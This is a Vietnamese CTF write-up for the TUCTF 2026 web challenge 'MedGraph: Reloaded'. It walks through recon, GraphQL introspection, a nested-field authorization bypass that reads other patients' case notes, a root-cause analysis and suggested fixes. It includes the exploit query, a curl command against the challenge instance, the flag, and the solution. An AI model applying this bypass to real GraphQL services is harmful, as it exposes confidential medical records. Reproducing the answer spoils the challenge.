---
title: "MedGraph: Reloaded"
ctf: "TUCTF 2026"
date: 2026-12-05
summary: "GraphQL chỉ kiểm tra quyền ở entry point: field lồng nhau lộ caseNotes của bệnh nhân khác và trả về flag."
tags:
  - graphql
  - authorization
  - flask
flag: "TUCTF{r00t_ch3cks_d0nt_c0v3r_th3_br4nch3s}"
order: 1
---

**Flag:** `TUCTF{r00t_ch3cks_d0nt_c0v3r_th3_br4nch3s}`

| | |
|---|---|
| Sự kiện | TUCTF 2026 |
| Challenge | MedGraph: Reloaded (web) |
| Target | `https://86c6c728c7ca44a1.instances.tuctf.com` |
| Tài khoản demo | `Demo:TUCTF` |
| Mục tiêu | Tìm "dấu hiệu xác minh quyền truy cập nội bộ" trong hồ sơ bệnh án mật của bệnh nhân |
| Ghi chú đề bài | Không cần vét cạn hay quét chuyên sâu |
| Ngày làm | 2026-12-05 |

## 1. Recon

Target nằm sau **envoy** (header `server: envoy`), ứng dụng là **Flask**:

- `/` là trang login, form POST về chính nó.
- `robots.txt`, `sitemap.xml`, `.git/HEAD`, `.env` → 404.
- Login `Demo:TUCTF` → `302 /dashboard`, set cookie:

```
session=eyJpZCI6MTAxLCJyb2xlIjoicGF0aWVudCJ9.axNTnQ.q6RllGQhePOev8fYqgwckPv1MeU
```

Cookie là Flask session ký, payload base64:

```json
{"id": 101, "role": "patient"}
```

- Các trang portal: `/dashboard`, `/appointments`, `/messages`, `/billing`, `/help` — đều là HTML tĩnh, không có endpoint ẩn lộ ra trong link.
- `/dashboard` nạp `/static/dashboard.js`; file này gọi **GraphQL** tại `/graphql`:

```js
const query = `query Dashboard {
  userData {
    id name age medicalHistory
    referrals { id reason specialist { id name department } }
  }
}`;
fetch('/graphql', { method: 'POST', ... })
```

Đây là bề mặt chính. Không cần fuzz đường dẫn.

## 2. GraphQL schema (introspection)

`__schema` trả về:

```
Query {
  userData
  patient(id: Int!)
  allPatients
  doctor(id: Int!)
  allDoctors
}
ViewerType { id, name, age, medicalHistory, referrals }
PatientType { id, name, age, medicalHistory, caseNotes }
SpecialistType { id, name, department, patients }
ReferralType { id, reason, specialist }
```

Không có mutation/subscription. Trường mật hiển nhiên là `PatientType.caseNotes`. `SpecialistType.patients` trả về `[PatientType]` — tức là từ một specialist có thể đi tiếp sang bệnh nhân, kèm `caseNotes`.

## 3. Dò access control ở các entry point

| Query | Kết quả |
|---|---|
| `userData { ... }` | OK — dữ liệu của chính Demo (id 101) |
| `patient(id: 101)` | OK — `caseNotes: "Demo chart: no confidential attachments."` |
| `patient(id: 1/100/102/999)` | `Access denied: you may only access your own patient chart.` |
| `allPatients` | `Access denied: the patient directory is restricted.` |
| `allDoctors` | `Access denied: the staff directory is restricted.` |
| `doctor(id: 410)` | `Access denied: the staff directory is restricted. Use your referral details.` |

Thông điệp của `doctor(id)` là gợi ý quan trọng:

> **"Use your referral details."**

Nghĩa là app *cố ý* cho phép đi từ referral sang specialist — nhưng chỉ qua nhánh `userData.referrals.specialist`, không qua `Query.doctor`.

## 4. Khai thác — authorization chỉ được kiểm ở gốc, không kiểm ở cạnh

`userData` đã được phép cho patient. Từ đó đi tiếp:

```
userData → referrals → specialist (SpecialistType) → patients (PatientType) → caseNotes
```

`SpecialistType.patients` không có resolver-level check. `Query.doctor` chặn, nhưng cùng object `SpecialistType` lại reachable qua nhánh referral, nên field `patients` resolve bình thường và trả toàn bộ bệnh nhân của bác sĩ đó, gồm cả `caseNotes`.

Query khai thác:

```graphql
{
  userData {
    referrals {
      specialist {
        patients {
          id name caseNotes
        }
      }
    }
  }
}
```

```bash
curl -sk -X POST 'https://86c6c728c7ca44a1.instances.tuctf.com/graphql' \
  -H 'Content-Type: application/json' \
  -b cj.txt \
  --data '{"query":"{userData{referrals{specialist{patients{id name caseNotes}}}}}"}'
```

Kết quả:

```json
{"data":{"userData":{"referrals":[{"specialist":{"patients":[
  {"caseNotes":"Confidential case note. Internal access-verification marker: TUCTF{r00t_ch3cks_d0nt_c0v3r_th3_br4nch3s}",
   "id":202,"name":"Morgan Vale"},
  {"caseNotes":"Follow-up scheduled. No outstanding actions.",
   "id":203,"name":"Jamie Rowan"}
]}}]}}}
```

Marker nằm trong `caseNotes` của bệnh nhân **Morgan Vale (id 202)** — đúng "hồ sơ bệnh án mật" mà đề mô tả.

## 5. Root cause

- Authorization được gắn vào **entry point** (`Query.doctor`, `Query.allPatients`) chứ không gắn vào **object/edge**.
- Cùng một `SpecialistType` được expose ở hai đường:
  - `Query.doctor(id)` — có kiểm tra staff.
  - `userData.referrals.specialist` — không kiểm tra staff (đúng thiết kế cho patient xem referral của mình).
- `SpecialistType.patients` không có kiểm tra riêng, nên path thứ hai trở thành đường vòng đọc được toàn bộ bệnh nhân + `caseNotes`.
- Đây là dạng **nested/field-level authorization gap** (broken object-level authorization qua graph), không phải IDOR id enumerable — vì vậy "không cần vét cạn" là đúng: chỉ cần một nested selection set.

## 6. Cách vá

- Enforce quyền staff ngay trên field `SpecialistType.patients` (và trên `PatientType.caseNotes`), không chỉ ở `Query.doctor` / `Query.allPatients`.
- Nguyên tắc: authorization phải theo **object**, không theo **đường đi tới object**; mọi field trả về dữ liệu nhạy cảm cần check độc lập với resolver gốc.
- Có thể giới hạn `patients` trả về đúng bệnh nhân liên quan tới referral của caller, thay vì toàn bộ danh sách của specialist.

## 7. Artifact

```
/home/wuang/work/recon/tuctf_medgraph/
├── WRITEUP.md        # file này
├── index.html        # trang login
├── dashboard.html    # dashboard sau login
├── dashboard.js      # JS gọi /graphql
├── schema.json       # introspection
├── cj.txt            # cookie jar (session Demo)
├── page_*.html       # appointments/messages/billing/help
└── login_*.txt/html  # request/response login
```
